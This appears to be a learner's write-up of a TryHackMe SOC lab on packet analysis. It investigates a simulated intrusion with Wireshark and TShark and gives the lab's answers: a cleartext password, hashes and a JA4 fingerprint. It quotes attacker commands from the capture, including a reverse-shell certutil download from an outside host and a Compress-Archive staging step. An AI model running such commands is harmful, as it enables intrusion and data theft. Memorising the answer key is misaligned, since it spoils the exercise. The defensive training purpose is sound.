# L2 - 12.5. Advanced Packet Analysis

### Task 1 - Introduction

**Scenario:** You are a SOC analyst at Nexus Financial Group investigating a confirmed intrusion against the Finance subnet. In the previous rooms, we identified a recurring beacon on `WKST-FINANCE-04` (`10.14.22.88`) communicating with `194.165.16.56`, confirmed a 5.3 MB staging exfiltration to `185.213.154.201`, and mapped the lateral movement path through `WKST-IT-ADMIN-02` to the Domain Controller. The investigation so far has relied on Zeek logs and Zui queries, which told us what connections existed and how much data moved. What they could not tell us is what those sessions actually contained.

### Task 2 - Triaging a Scan Alert

**The Alert:** The NIDS console shows two correlated alerts on the Finance perimeter sensor at 03:14:27 UTC on 2025-11-14:

Two questions need answering: is the scan real, and is the connection to `194.165.16.56` benign or a beacon? The PCAP at`/home/ubuntu/captures/investigation.pcap` covers 02:30 to 04:00 UTC for the Finance subnet, so both alert timestamps sit inside our evidence window.

![Scan alert triage workflow.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782899485445.svg)

**Confirming the Scan in Wireshark:**  `ip.src == 10.14.22.88 and tcp.flags.syn == 1 and tcp.flags.ack == 0 and tcp.dstport == 445`.

![Wireshark SYN scan filter results.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1783061187945.png)

The packet list shows SYN-only packets targeting many distinct destination addresses inside a four-minute window, all targeting TCP/445 (SMB). One SYN per host with no completed three-way handshake on the majority of attempts is the signature of a **TCP SYN (stealth) scan**. The scanner sends a SYN, decides the port status from the response (SYN/ACK or RST), and never completes the handshake.

We can rule out an application bug because a legitimate client does not touch this many SMB hosts in four minutes. This is active, deliberate reconnaissance. The first alert is a true positive mapping to **MITRE ATT&CK T1046 (Network Service Discovery)**. Expanding the**Transmission Control Protocol > Flags** node shows the`SYN` flag set and the`ACK` flag cleared.

![Wireshark SYN flag details.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780206982699.png)

**The Same Investigation in TShark** 

```bash
ubuntu@tryhackme:~$ cd /home/ubuntu/captures/
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap -Y "ip.src == 10.14.22.88 and tcp.flags.syn == 1 and tcp.flags.ack == 0 and tcp.dstport == 445" -T fields -e frame.time -e ip.dst -e tcp.dstport | head -n 5
Nov 14, 2025 02:54:27.000000000 UTC	10.14.30.1	445
Nov 14, 2025 02:54:29.127652000 UTC	10.14.30.2	445
...
```

To find the number of packets, pipe the destination IP field to  `sort -u | wc -l`. That gives the unique destination count without relying on what happens to be visible in the Wireshark packet pane.

**Pivoting to the Second Alert:** The connection to `194.165.16.56` using the display filter`ip.addr == 194.165.16.56`.

![Wireshark C2 host packet filter results.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1783061187981.png)

The packet list shows every packet associated with that host, not one row per session. Seeing a few hundred displayed packets here is expected because each TCP session contains handshake packets, application data, acknowledgements, and teardown packets.

To count sessions instead of packets, open **Statistics > Conversations** in Wireshark, switch to the**TCP** tab, and filter by`194.165.16.56`. The conversation rows represent TCP sessions, while the packet list still shows each handshake, request, response, acknowledgement, and teardown packet.

![Wireshark TCP conversations view.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780208351845.png)

**TTL and IP Identification Verification:** Before leaving the network layer, let us verify the scan originates from our internal host and is not spoofed. Expand the IPv4 layer in the packet details pane:

![Wireshark IPv4 header details.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780208351878.png)

The `ip.ttl` reads`63`. A fresh Linux host emits packets with a TTL of`64`. One hop through our access switch decrements this to`63`, which is consistent with an origin on our local subnet. The`ip.id` values also increment monotonically, confirming a single origin generating consecutive packets rather than spoofed traffic.

**Answer the questions below**

> How many unique destination IPs does `10.14.22.88` scan inside the capture window?
> 

 87

Run the query below in Wireshark:

```
ip.src == 10.14.22.88 and tcp.flags.syn == 1 and tcp.flags.ack == 0 and tcp.dstport == 445
```

This filter isolates initial TCP connection requests (SYN packets) sent from IP address 10.14.22.88 attempting to connect to SMB file-sharing services on port 445.

> How many plain HTTP beacon requests from `10.14.22.88` to `194.165.16.56` are present in the capture?
> 

 23

```
ip.src == 10.14.22.88 && ip.dst == 194.165.16.56 && http.request
```

This filter captures all HTTP requests sent directly from source IP 10.14.22.88 to destination IP 194.165.16.56.

### Task 3 - Confirming HTTP C2

The sessions connecting to `194.165.16.56` have all the hallmarks of a classic beacon: regular intervals, low jitter, and similar byte counts. Threat intelligence enrichment associates the observed host header with an intrusion framework profile, but the PCAP still needs to prove what the traffic carries.

Now, we need to dig into the packet content to prove this is a live command and control (C2) channel. We will analyze the plain HTTP sessions on TCP port 80. We will come back to the encrypted TLS sessions in Task 6 once we have covered handshake-analysis techniques.

![HTTP C2 beacon analysis.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782899516477.svg)

**Reading the HTTP Request Line:** `http.request and ip.dst == 194.165.16.56`. The packet list narrows to the plain HTTP beacon requests. Expanding the packet details pane on any of these requests shows:

![Wireshark HTTP request details.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780221981132.png)

Let us break down three critical findings here:

- First, every request hits the exact same URI. Legitimate application APIs almost never exhibit that level of extreme URI concentration from a single client.
- Second, the User-Agent string masquerades as Internet Explorer 11 on Windows 10, a deprecated combination that legitimate modern browsers do not use.
- Third, the Cookie field contains a base64-encoded string, which is highly suspicious for a simple check-in endpoint that should only carry standard session identifiers.

**Extracting the Pattern Across the Capture:** Beacon Pattern Extraction

```bash
ubuntu@tryhackme:~$ tshark -r /home/ubuntu/captures/investigation.pcap -Y "http.request and ip.dst == 194.165.16.56" -T fields -e ip.src -e http.host -e http.request.uri -e http.user_agent | sort -u
10.14.22.88	<REDACTED>	<REDACTED>	Mozilla/5.0 (compatible; MSIE 11.0; Windows NT 10.0)
```

**Following the Stream:** TShark Stream Follow 

```bash
ubuntu@tryhackme:~$ tshark -r /home/ubuntu/captures/investigation.pcap -q -z "follow,tcp,ascii,2"
===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 2
Node 0: 10.14.22.88:49301
Node 1: 194.165.16.56:80
GET <REDACTED> HTTP/1.1
Host: <REDACTED>
User-Agent: Mozilla/5.0 (compatible; MSIE 11.0; Windows NT 10.0)
Cookie: session=eyJpbXBsYW50X2lkIjoiRk5DLTA0In0=

	HTTP/1.1 200 OK
	Server: nginx
	Content-Type: application/json
	Content-Length: 38

	{"status":"ok","cmd":"<REDACTED>"}
===================================================================
```

**Decoding the Command:** Base64 Command Decode

```bash
ubuntu@tryhackme:~$ echo "<REDACTED>" | base64 -d
<REDACTED>
```

With the C2 confirmed, we capture the indicators in a form we can hand to detection engineering:

| **Indicator** | **Value** | **Source** |
| --- | --- | --- |
| C2 IP | `194.165.16.56` | TCP destination across all beacon sessions |
| C2 domain | `<REDACTED>` | HTTP Host header |
| Beacon URI | `<REDACTED>` | HTTP request line |
| Beacon User-Agent | IE11 on Windows 10 string | HTTP request header |
| First decoded command | `<REDACTED>` | Base64 of the `cmd` field in the JSON response |

**Answer the questions below**

> What is the request URI that every HTTP beacon from 10.14.22.88 targets?
> 

 /api/v2/check

Right-click on the IP address, go to **Follow**, then select **TCP Stream**.

![image.png](L2%20-%2012%205%20Advanced%20Packet%20Analysis/image.png)

> What command does the base64 value in the cmd field decode to?
> 

 whoami

### Task 4 - Reconstructing Sessions From Streams

Reassembling raw packets into application-layer streams is how we extract cleartext credentials, recover typed commands, and reconstruct multi-stage download chains.

![Stream reconstruction workflow.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782899551982.svg)

**Credential Harvesting in Cleartext FTP:**  **Follow > TCP Stream** reveals the cleartext credentials:

```
220 (vsFTPd 3.0.5)
USER administrator
331 Please specify the password.
PASS <REDACTED>
230 Login successful.
SYST
215 UNIX Type: L8
PORT 10,14,22,88,193,205
200 PORT command successful. Consider using PASV.
LIST
150 Here comes the directory listing.
226 Directory send OK.
RETR /backup/customer_db_export.csv
150 Opening BINARY mode data connection for /backup/customer_db_export.csv (4891230 bytes).
226 Transfer complete.
```

The administrator password is transmitted in cleartext, and the file `/backup/customer_db_export.csv` was retrieved. Standard connection logs only show that a connection was accepted; reassembling the stream is required to capture the credential value and retrieved filename.

FTP Credential Extraction

```bash
ubuntu@tryhackme:~$ tshark -r /home/ubuntu/captures/investigation.pcap -Y 'ftp.request.command == "USER" or ftp.request.command == "PASS"' -T fields -e ftp.request.command -e ftp.request.arg
USER	administrator
PASS	<REDACTED>
```

**Interactive Reverse Shell Reconstruction:** The suspect host connects to a secondary actor host on `194.165.16.78` on TCP port 4444. This destination port is commonly used by offensive frameworks, flagging it as a potential reverse shell. Filter the PCAP with `tcp.port == 4444` and follow the TCP stream:

```
Microsoft Windows [Version 10.0.19045.3693]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32> <REDACTED>
nexusfinance\administrator

C:\Windows\system32> certutil.exe -urlcache -f https://files.cdn-delivery.net/<REDACTED> <REDACTED>
****  Online  ****
CertUtil: -urlcache command completed successfully.

C:\Windows\system32> <REDACTED>
```

The attacker verified their administrative shell with an identity check, then used `certutil.exe` to download a secondary payload.

**Multi-Stage HTTP Delivery Chains:** Let us trace the redirect location by filtering for 302 responses: HTTP Redirect Location Extraction

```bash
ubuntu@tryhackme:~$ tshark -r /home/ubuntu/captures/investigation.pcap -Y "http.response.code == 302" -T fields -e frame.time -e ip.src -e http.location
Nov 14, 2025 03:16:20.022500000 UTC	203.0.113.50	https://files.cdn-delivery.net/<REDACTED>
```

The command extracts the target redirect URL. Blocking only the intermediate URL is insufficient; detection engineering needs the final delivery host (`files.cdn-delivery.net`) to prevent future campaigns.

**Answer the questions below**

> Following the FTP control stream from the investigation PCAP, what password is transmitted in cleartext?
> 

 S3cur3P@ssw0rd!

```
tshark -r /home/ubuntu/captures/investigation.pcap -Y 'ftp.request.command == "USER" or ftp.request.command == "PASS"' -T fields -e ftp.request.command -e ftp.request.arg

```

This command reads the specified PCAP file and extracts all plain-text FTP usernames and passwords sent during authentication attempts.

> What PowerShell command in the reverse shell packages the Documents folder?
> 

```
 Compress-Archive -Path C:\Users\jsmith\Documents\* -DestinationPath C:\Temp\docs.zip
```

This PowerShell command compresses all files and folders inside C:\Users\jsmith\Documents\ into a ZIP archive saved at C:\Temp\docs.zip.

Select the packet, right-click, then go to **Follow** > **TCP Stream**.

![image.png](L2%20-%2012%205%20Advanced%20Packet%20Analysis/image%201.png)

> Following the 302 redirect chain, what is the name of the malicious file accessed from the compromised machine?
> 

winservice-patch-4891.pdf

```
tshark -r /home/ubuntu/captures/investigation.pcap -Y "http.response.code == 302" -T fields -e frame.time -e ip.src -e http.location

```

This command parses the PCAP file to extract the timestamp, source IP, and target redirection URL for all HTTP 302 redirect responses.

### Task 5 - Extracting Artifacts From PCAPs

In this task, we will transition the PCAP from analysis material into evidence we can package and ship.

![PCAP artifact extraction workflow.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782899580554.svg)

**File Extraction in Wireshark:** Let us begin by opening **File > Export Objects > HTTP** with the investigation PCAP loaded.

![Wireshark HTTP object export.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780227326778.png)

First, the executable is trying to hide behind a `.pdf` extension, but Wireshark's MIME detection reveals its true identity as a Windows PE (`application/x-dosexec`). Remember, a file extension is just a label, which we should never trust. The actual file structure is what matters. Second, that 5.3 MB POST request to `185.213.154.201` directly matches the staging exfiltration flagged 

MIME detection is the process software uses to identify a file's actual content type (such as image/jpeg or application/json) by inspecting its binary signature, contents, or metadata, rather than relying solely on its file extension.

In the **Export Objects** dialog, highlight the executable row and the 5.3 MB upload row. Click **Save** for each file, and write both files to `/home/ubuntu/extracted/`. Because the first file is a Windows PE in disguise, rename the saved copy to its real extension so downstream tools (sandbox uploaders, AV scanners, hashing utilities that key off extension) handle it correctly. The `upload` artifact is the staging ZIP, so we rename it to a meaningful filename for the evidence package:

```bash
ubuntu@tryhackme:~/extracted$ mv winservice-patch-4891.pdf winservice-patch-4891.exe
ubuntu@tryhackme:~/extracted$ mv upload backup_archive.zip
ubuntu@tryhackme:~/extracted$ sha256sum winservice-patch-4891.exe backup_archive.zip
<REDACTED>  winservice-patch-4891.exe
<REDACTED>  backup_archive.zip
```

**Query Explanation:** The above command renames the extracted files to match their true file signatures and calculates their SHA256 hashes to establish unique cryptographic identifiers for threat intelligence sharing. Running `sha256sum` gives us our primary threat indicators. The file name or the URI path is not the evidence; the underlying bytes are, and the hash is the definitive cryptographic identity of those bytes for the threat intelligence handoff.

**Cross-Referencing the Threat Feed:** The attached VM also includes a reference threat feed at `/home/ubuntu/references/threat_feed.txt` containing 11 known-bad hashes mapped to malware families. Go to `/home/ubuntu/references/` and cross-check the extracted hashes against it: Threat Feed Cross-Reference: Dropper

```bash
ubuntu@tryhackme:~/references$ grep "<REDACTED>" threat_feed.txt
<REDACTED>	<REDACTED>	2025-11-10	high
```

**Query Explanation:** The query above searches the local threat intelligence feed file for the SHA256 hash of the dropper file to identify if it matches a known threat profile. Threat Feed Cross-Reference: Exfil Archive

```bash
ubuntu@tryhackme:~$ grep "<REDACTED>" threat_feed.txt
<REDACTED>	Staging Archive	2025-11-10	high
```

**Query Explanation:** Searches the threat intelligence feed for the SHA256 hash of the exfiltrated ZIP archive to identify if it has been observed in previous incidents.

Two matches are confirmed. The executable maps to a known dropper family, and `backup_archive.zip` is the 5.3 MB staging archive whose hash first appeared. The packet extraction closes the loop: a hash that lived in Zeek log metadata has now been verified against the actual extracted file content.

**The Same Job in TShark:** For batch work, headless analysis machines, or scripted IR pipelines, TShark's `--export-objects` flag does the same job without the GUI:

```bash
ubuntu@tryhackme:~$ mkdir -p /home/ubuntu/extracted
ubuntu@tryhackme:~$ cd /home/ubuntu/captures/
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap --export-objects http,/home/ubuntu/extracted/
ubuntu@tryhackme:~$ cd /home/ubuntu/extracted && sha256sum *
<REDACTED>  index(1).php
<REDACTED>  index.php
<REDACTED>  upload
<REDACTED>  winservice-patch-4891.pdf
```

**Query Explanation:** Creates the destination directory using mkdir -p, runs TShark in read mode (-r) to export all HTTP objects to that directory (--export-objects http, path), and then runs sha256sum on the exported files to get their hashes.

The command reads the PCAP and writes every reassembled HTTP object into the target directory using the filename observed in the HTTP transfer. The small PHP objects are expected redirect or check responses, while the archive and staged payload are the files worth hashing for evidence. The same rename we did manually after the GUI extraction applies if we want the extension to match the content. The same `--export-objects` flag exists for `smb`, `ftp-data`, `imf` (SMTP), and `tftp`; the resulting hash manifest is an evidence package ready for SIEM or TIP ingestion.

**Credential Extraction at Scale:** FTP Credential Bulk Extraction

```bash
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap -Y "ftp.request.command == \"USER\" or ftp.request.command == \"PASS\"" -T fields -e frame.time -e ip.src -e ip.dst -e ftp.request.command -e ftp.request.arg
Nov 14, 2025 03:10:14.180000000 UTC	10.14.22.88	192.168.100.5	USER	administrator
Nov 14, 2025 03:10:14.480000000 UTC	10.14.22.88	192.168.100.5	PASS	<REDACTED>
```

**Query Explanation:** Reads the capture file (`-r`), filters for FTP command traffic matching USER or PASS (`-Y`), and extracts specific fields (`-T fields -e frame.time -e ip.src -e ip.dst -e ftp.request.command -e ftp.request.arg`) to identify credentials across the entire capture. For HTTP Basic Auth, the same field-extraction approach pulls every `Authorization: Basic ...` header in a capture. The investigation capture contains one legacy HTTP-authenticated session where the operators attempted to pivot through the internal intranet portal. The filter and decoder pattern looks like this: HTTP Basic Auth Extraction

```bash
ubuntu@tryhackme:~$ tshark -r /home/ubuntu/captures/investigation.pcap -Y "http.authorization" -T fields -e ip.src -e http.host -e http.authorization
10.14.22.88	intranet.nfg.local	Basic <REDACTED>ubuntu@tryhackme:~$ echo "<REDACTED>" | base64 -d
<REDACTED>
```

**Query Explanation:** Extracts the source IP, Host header, and basic authentication string (`-T fields -e ip.src -e http.host -e http.authorization`) from HTTP requests that contain authentication headers, then uses `base64 -d` to decode the encoded string to cleartext. Any time `http.authorization` returns a row, the base64 string after `Basic` decodes to the username and password in cleartext. Confirming cleartext credentials inside HTTP headers gives the team another account to queue for immediate password rotation.

**Packaging the Evidence PCAP:** When handing artifacts to incident response, we ship a focused PCAP rather than the full 2 GB capture. The `-w` flag writes matching packets to a new file: Evidence PCAP Extraction

```bash
ubuntu@tryhackme:~$ mkdir -p /home/ubuntu/evidence
ubuntu@tryhackme:~$ tshark -r /home/ubuntu/captures/investigation.pcap -Y "ip.addr == 185.213.154.201" -w /home/ubuntu/evidence/exfil_traffic.pcap
```

**Query Explanation:** Creates the evidence directory if it does not already exist, reads the capture file (`-r`), filters for traffic associated with the exfiltration IP (`-Y "ip.addr == 185.213.154.201"`), and writes the matching packets (`-w`) to a new, focused evidence capture file. The command above extracts only packets involving the exfiltration IP and writes them to a new PCAP file. The result is smaller, opens faster, stays focused because no unrelated traffic is exposed, and is reproducible because the filter expression documents exactly what was included. Verify the output with `capinfos`:

```bash
ubuntu@tryhackme:~$ capinfos /home/ubuntu/evidence/exfil_traffic.pcap
File name:           /home/ubuntu/evidence/exfil_traffic.pcap
File type:           Wireshark/... - pcapng
File encapsulation:  Ethernet
Number of packets:   3,986
File size:           5,918 kB
Data size:           5,782 kB
Capture duration:    2.013856 seconds
First packet time:   2025-11-14 03:18:42.000000
Last packet time:    2025-11-14 03:18:44.013856
```

**Query Explanation:** Runs `capinfos` on the newly created evidence PCAP to generate a summary report of its packet count, size, duration, and time boundaries. The summary (packet count, start/end times, total bytes, format) is the metadata to attach to the evidence report.

**Forensics Value:** Extracting files and credentials from raw packets turns network traffic into actionable threat intelligence. Renaming files to match their true MIME types and hashing them allows analysts to cross-reference threat feeds, while exporting credentials enables prompt account remediation. By slicing large captures into small, focused evidence PCAPs, we preserve the chain of custody and make handoffs to incident response teams efficient and precise.

**Answer the questions below**

> Using Export Objects > HTTP, extract the executable from the investigation PCAP. What is its SHA256 hash?
> 

 4ec66c72e7d80620891118cb32206771ac37a227b6e77a2549b046748d8c234b

> What is the SHA256 hash of the 5.3 MB archive POSTed to 185.213.154.201?
> 

d17a83cf82a3cf4e5b3891e8b0923d00b22181e3079624cec60ca105c0eaf369 

![image.png](L2%20-%2012%205%20Advanced%20Packet%20Analysis/image%202.png)

> Which malware family does the cross-reference against threat_feed.txt assign to the extracted executable?
> 

Cobalt Strike

Firstly, right-click on the IP address, select **Follow** > **HTTP Stream**, and save the file.

![image.png](L2%20-%2012%205%20Advanced%20Packet%20Analysis/image%203.png)

### Task 6 - TLS Handshakes and JA4 Fingerprints

The HTTP beacons in Task 3 gave us clear command content, but the same host also talks to `194.165.16.56` over TLS. When payloads are encrypted, the packet analyst still has handshake metadata to work with: the Server Name Indication (SNI), the certificate subject, the issuer chain, and the JA4 fingerprint produced by the Client Hello.

![TLS handshake fingerprinting workflow.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782899610326.svg)

In this task, we use those handshake fields to prove that the encrypted sessions belong to the same C2 infrastructure and to produce an indicator that survives changes in URI paths or HTTP headers.

**Filtering the TLS Sessions:** Open `/home/ubuntu/captures/investigation.pcap` in Wireshark and apply the display filter below:

```
tls and ip.addr == 194.165.16.56
```

![Wireshark TLS session filter results.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782990881917.png)

The packet list narrows to the encrypted sessions between `10.14.22.88` and the C2 host. In this capture, the Client Hello does not expose a useful SNI value, so we pivot to the server certificate and the JA4 fingerprint instead. Those two handshake artifacts still let us tie the encrypted sessions to the same C2 infrastructure family.

**Certificate Subject Review:** The server certificate is the next field to inspect. In Wireshark, select a Certificate packet and expand **Transport Layer Security > Handshake Protocol: Certificate > Certificate > Subject**. The common name is the field we care about.

![TLS certificate subject details.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782990882036.png)

From the command line, extract the certificate bytes and pass them to `openssl` so the subject is decoded exactly as it appears in the certificate.

```bash
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap -Y "ip.src == 194.165.16.56 and tls.handshake.certificate" -T fields -e tls.handshake.certificate | sed -n '1p' | tr -d ':' | xxd -r -p | openssl x509 -inform DER -noout -subject
subject=C = US, O = Microsoft, CN = <REDACTED>
```

**Query Explanation:** The query above reads the capture file, filters for certificate packets sent by the C2 host, extracts the DER certificate bytes, removes byte separators, converts the hex stream back into binary with `xxd`, and asks `openssl x509` to print the certificate subject.

**JA4 Fingerprints from the Client Hello:** JA4 fingerprints describe the shape of a TLS Client Hello. They are useful because operators can change domains or certificates faster than they can change the TLS library and configuration embedded in the implant. For this capture, every Client Hello sent to the C2 host produces the same JA4 value.

```bash
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap -Y "ip.dst == 194.165.16.56 and tls.handshake.type == 1" -T fields -e ip.src -e ip.dst -e tls.handshake.extensions_server_name -e tls.handshake.ja4 | sort -u
10.14.22.88	194.165.16.56		<REDACTED>
```

**Query Explanation:** This query filters for TLS Client Hello packets sent to the C2 IP, then extracts the source, destination, SNI field, and JA4 field. The SNI column is blank in this capture, but sorting unique rows confirms that the encrypted C2 traffic has one stable TLS fingerprint. The certificate CN and JA4 value give detection engineering two useful pivots. The CN ties the encrypted traffic back to the same domain story as the HTTP beacon, while the JA4 value describes the TLS client behavior independently of the visible hostname.

**Forensics Value:** Encrypted traffic does not make packet analysis blind. Handshake metadata lets us identify the infrastructure, tie TLS activity to the same infected host, and produce indicators that remain useful even when the payload cannot be decrypted.

**Answer the questions below**

> What is the subject CN on the exported C2 certificate?
> 

 [update.softpatch-cdn.com](http://update.softpatch-cdn.com/)

> What JA4 fingerprint does every Client Hello to the C2 host produce?
> 

 t13d040400_98dd3bb0ed34_34f36fd09b12

![image.png](L2%20-%2012%205%20Advanced%20Packet%20Analysis/image%204.png)

### Task 7 - Exfiltration and Protocol Abuse

By this point, Zeek and Zui have shown the shape of the intrusion: the beacon, the staging upload, and the unusual external connections. The packet capture lets us check the traffic that higher-level logs only summarized. In this task, we look for activity that often hides in plain sight: DNS tunneling, oversized ICMP payloads, and services running on ports where they do not belong.

We finish by turning those packet-level findings into a small IOC package: external IPs, HTTP hosts, DNS queries, JA4 fingerprints, and extracted file hashes. That gives the incident response team something they can use without replaying the whole investigation.

![Protocol abuse detection workflow.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1782899659218.svg)

**DNS Tunneling at the Packet Level:** DNS tunneling utilities like Iodine, Dnscat2, or DNSExfiltrator work by smuggling data inside DNS query subdomains and TXT record responses. When hunting for this activity in raw traffic, keep an eye out for three classic indicators: long, high-entropy subdomains, unusually large TXT responses, and a high frequency of queries hitting a single parent domain. Let us examine the DNS traffic by applying the hunting filter in Wireshark:

```
dns.qry.name matches "^[a-zA-Z0-9]{25,}\\."
```

![Wireshark DNS tunnel queries.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780232557690.png)

The Wireshark `matches` operator runs a PCRE-style regular expression against the field value. Reading the pattern left to right:

- `^` anchors the match at the very start of the query name.
- `[a-zA-Z0-9]{25,}` requires 25 or more consecutive letters or digits (the long, random-looking label that tunnel tools produce)
- `\\.` requires a literal dot immediately after, meaning the regex only matches queries whose first DNS label is at least 25 characters of alphanumerics before the first subdomain separator.
    - The double backslash escapes the dot inside Wireshark's display-filter string syntax. The packet list narrows to queries whose first label has 25 or more alphanumeric characters.

Notice these queries are landing consistently every two seconds. Legitimate application lookups rarely produce subdomains this long or dense. What we are looking at here is raw data being chopped up, encoded into the DNS structure, and shipped outbound one query at a time.

For batch confirmation, let us use tshark again to extract TXT record queries and their response payloads: DNS TXT Record Extraction

```bash
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap -Y "dns.qry.type == 16" -T fields -e frame.time -e ip.src -e dns.qry.name -e dns.txt
Nov 14, 2025 03:25:17.621510000 UTC    10.14.22.88    7p6mn2v7k2pqfzdijmpjaq7tinu3vqxllqgrqmnu.exfil.<REDACTED>.net
Nov 14, 2025 03:25:17.626510000 UTC    8.8.8.8    7p6mn2v7k2pqfzdijmpjaq7tinu3vqxllqgrqmnu.exfil.<REDACTED>.net
Nov 14, 2025 03:25:26.030447000 UTC    10.14.22.88    bgjkbkjvgrdaqy7d5y5f2euuakxne4d7z.exfil.<REDACTED>.net
Nov 14, 2025 03:25:26.035447000 UTC    8.8.8.8    bgjkbkjvgrdaqy7d5y5f2euuakxne4d7z.exfil.<REDACTED>.net
[additional TXT query rows omitted]
```

**Query Explanation:** Reads the capture file (`-r`), filters for DNS queries of type 16 / TXT records (`-Y "dns.qry.type == 16"`), and extracts the packet timestamp, source IP, DNS query name, and DNS response TXT payload (`-T fields -e frame.time -e ip.src -e dns.qry.name -e dns.txt`). Long base64 values in `dns.txt` confirm that data is flowing inbound through the TXT records, allowing the implant to receive the operator's instructions back within what appears to be a normal TXT lookup.

**ICMP Tunneling:** Standard, legitimate ICMP echo requests carry small, predictable payloads. For example, a Linux `ping` command defaults to a 64-byte alphabetical pattern, while Windows uses a static 32-byte payload. ICMP tunnel tools bypass firewall rules by stuffing outbound data directly into the ping payload, creating massive packets that carry raw binary headers and content rather than the expected pattern. Apply the filter in Wireshark:

```
icmp.type == 8 and frame.len > 100
```

The packet list shows:

![Wireshark large ICMP packets.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780232557709.png)

Expanding the `Data` field in the packet details pane:

![Wireshark ICMP gzip payload.](https://cdn-images.tryhackme.com/user-uploads/5e8dd9a4a45e18443162feab/room-content/5e8dd9a4a45e18443162feab-1780232557667.png)

Notice the first three bytes `1f 8b 08`, which form the [gzip magic number(opens in new tab)](https://asecuritysite.com/forensics/magic). No legitimate ping carries gzip data, so the match is definitive. Let us use TShark to confirm this with the query below: ICMP Tunnel Payload Inspection

```bash
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap -Y "icmp.type == 8 and frame.len > 100" -T fields -e frame.time -e ip.src -e ip.dst -e frame.len -e data.data | head -3
Nov 14, 2025 03:25:15.000000000 UTC	10.14.22.88	198.51.100.10	1042	1f8b08000000000000ffd65...
Nov 14, 2025 03:25:26.551259000 UTC	10.14.22.88	198.51.100.10	1042	1f8b08000000000000ffbcb...
Nov 14, 2025 03:25:37.319082000 UTC	10.14.22.88	198.51.100.10	1042	1f8b08000000000000ff227...
```

**Query Explanation:** Reads the capture file (`-r`), filters for ICMP echo requests with frame length greater than 100 bytes (`-Y "icmp.type == 8 and frame.len > 100"`), extracts the timestamp, source IP, destination IP, length, and raw payload data (`-T fields -e frame.time -e ip.src -e ip.dst -e frame.len -e data.data`), and uses `head -3` to show the first three packets.

**Protocol-Port Mismatch:** Wireshark dissects by behavior, not by port number. If the dissector labels traffic on TCP/443 as SSH, it is SSH regardless of the port number. Let us hunt for SSH banners on non-standard ports. The SSH protocol opens with a server-side banner that always starts with the ASCII string `SSH-2.0`, which in hex is `53 53 48 2d 32 2e 30`. The `frame contains` operator scans the whole frame payload for that byte sequence. This is more reliable than `data.data contains`, which only matches when the dissector has labeled the payload as raw data, and will not fire when Wireshark has already classified the bytes as another protocol: SSH on Non-Standard Port Detection

```bash
ubuntu@tryhackme:~/captures$ tshark -r investigation.pcap -Y "frame contains 53:53:48:2d:32:2e:30 and tcp.port != 22 and tcp.port != 2222" -T fields -e frame.time -e ip.src -e ip.dst -e tcp.srcport -e tcp.dstport
Nov 14, 2025 03:30:00.030000000	198.51.100.20	10.14.22.88	443	55555
Nov 14, 2025 03:30:00.050000000	10.14.22.88	198.51.100.20	55555	443
```

**Query Explanation:** Reads the capture file (`-r`), filters for packets containing the SSH-2.0 banner hex signature `53:53:48:2d:32:2e:30` where TCP port is not 22 or 2222 (`-Y "frame contains 53:53:48:2d:32:2e:30 and tcp.port != 22 and tcp.port != 2222"`), and extracts the timestamp, source and destination IPs, and source and destination ports.

Two rows are the expected result, and each one tells us something different. The first row is the **server banner**, sent from the external host on TCP/443 back to the internal client; that packet proves a real SSH server is answering on a port that should be carrying HTTPS. The second row is the **client banner**, sent from the internal host to TCP/443 on the external host; it confirms that the client side of the handshake has completed and the session is functional, not just an idle scan attempt. Both halves of the SSH banner exchange (`SSH-2.0-<server_string>` and `SSH-2.0-<client_string>`) are matched by the `SSH-2.0` byte sequence, which is why one tunnel produces two rows.

An SSH session terminating on an external IP on port 443 strongly suggests the attacker is tunneling SSH through what appears to be HTTPS, evading perimeter rules that allow 443 for web traffic. Notice this is a different host (`198.51.100.20`) from the ICMP tunnel destination (`198.51.100.10`) because the operator is splitting cleartext-ICMP and SSH-tunnel traffic across two separate IPs in the same /24, which complicates rule-writing if the detection engineer only blocks one address.

**An IOC Extraction Pipeline:** Everything we have run so far has been a single command answering a single question. Real incident handoff wants a structured package, produced the same way every time. The script at `/home/ubuntu/scripts/extract_iocs.sh` is exactly that pipeline:

```bash
